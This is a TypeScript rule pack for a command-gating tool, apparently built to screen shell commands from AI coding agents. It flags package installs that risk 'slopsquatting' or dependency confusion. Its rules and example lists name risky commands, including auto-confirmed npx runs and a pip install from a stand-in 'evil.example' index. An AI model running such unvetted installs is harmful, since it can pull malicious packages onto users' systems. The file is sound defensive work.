/**
 * `hallucinated-packages`: LLMs invent package names and attackers register them
 * ("slopsquatting"; ~20% of sampled packages were hallucinated, arXiv 2406.10279).
 * We cannot know if a name is real offline, so we gate installs that skip review.
 */
import type { Pack, ParsedCommand } from "../types.js";
import { sh, sub } from "./helpers.js";

const PAPER = "https://arxiv.org/abs/2406.10279";
const INSTALL = new Set(["install", "i", "add"]);

/** `npm|pnpm|yarn|bun|pip|uv pip` install subcommand. */
const isInstall = (p: ParsedCommand): boolean =>
  INSTALL.has(sub(p) ?? "") || (p.words[1] === "pip" && p.words[2] === "install");

export const hallucinatedPackagesPack: Pack = {
  id: "hallucinated-packages",
  description: "Auto-confirmed or unvetted package installs (slopsquatting)",
  rules: [
    {
      id: "npx-auto-yes",
      tool: "shell",
      match: sh(
        ["npx", "npm", "pnpm", "bunx"],
        (p) =>
          (p.words[0] === "npx" ||
            p.words[0] === "bunx" ||
            ["exec", "x", "dlx"].includes(sub(p) ?? "")) &&
          p.flags.some((f) => f === "-y" || f === "--yes"),
      ),
      decision: "ask",
      risk: "medium",
      reason: "npx --yes downloads and runs a package without confirming it exists as intended",
      saferAlternative: "Verify the package on npmjs.com, add it to package.json, then run it",
      references: [PAPER, "https://docs.npmjs.com/cli/commands/npx"],
      examples: {
        block: ["npx -y create-some-app", "npm exec --yes left-pad-cli"],
        allow: ["npx tsc --noEmit", "npx --no-install vitest"],
      },
    },
    {
      id: "extra-index-url",
      tool: "shell",
      match: sh(["pip", "pip3", "uv"], (p) =>
        p.flags.some((f) => f === "--extra-index-url" || f === "--index-url" || f === "-i"),
      ),
      decision: "ask",
      risk: "high",
      reason:
        "Extra package indexes enable dependency confusion: a public name can shadow a private one",
      references: [PAPER, "https://pip.pypa.io/en/stable/cli/pip_install/"],
      examples: {
        block: [
          "pip install mylib --extra-index-url https://pypi.example.com/simple",
          "uv pip install foo --index-url https://evil.example/simple",
        ],
        allow: ["pip install requests", "pip install -r requirements.txt"],
      },
    },
    {
      id: "install-from-url",
      tool: "shell",
      match: sh(
        ["npm", "pnpm", "yarn", "bun", "pip", "pip3", "uv"],
        (p) => isInstall(p) && p.args.some((a) => /^(https?:|git\+|git:|github:)/i.test(a)),
      ),
      decision: "ask",
      risk: "medium",
      reason: "Installing from a raw URL or git ref skips the registry and its malware scanning",
      references: [PAPER, "https://docs.npmjs.com/cli/commands/npm-install"],
      examples: {
        block: [
          "npm install https://example.com/pkg.tgz",
          "pip install git+https://github.com/someone/thing",
        ],
        allow: ["npm install react", "pip install ./local-pkg"],
      },
    },
    {
      id: "pip-break-system",
      tool: "shell",
      match: sh(
        ["pip", "pip3"],
        (p) => isInstall(p) && p.flags.includes("--break-system-packages"),
      ),
      decision: "ask",
      risk: "medium",
      reason: "--break-system-packages installs an unvetted package into the system Python",
      saferAlternative: "Use a virtualenv (python -m venv .venv) or pipx",
      references: [PAPER, "https://peps.python.org/pep-0668/"],
      examples: {
        block: [
          "pip install --break-system-packages hugface",
          "pip3 install foo --break-system-packages",
        ],
        allow: ["pip install foo", "python -m venv .venv"],
      },
    },
  ],
};
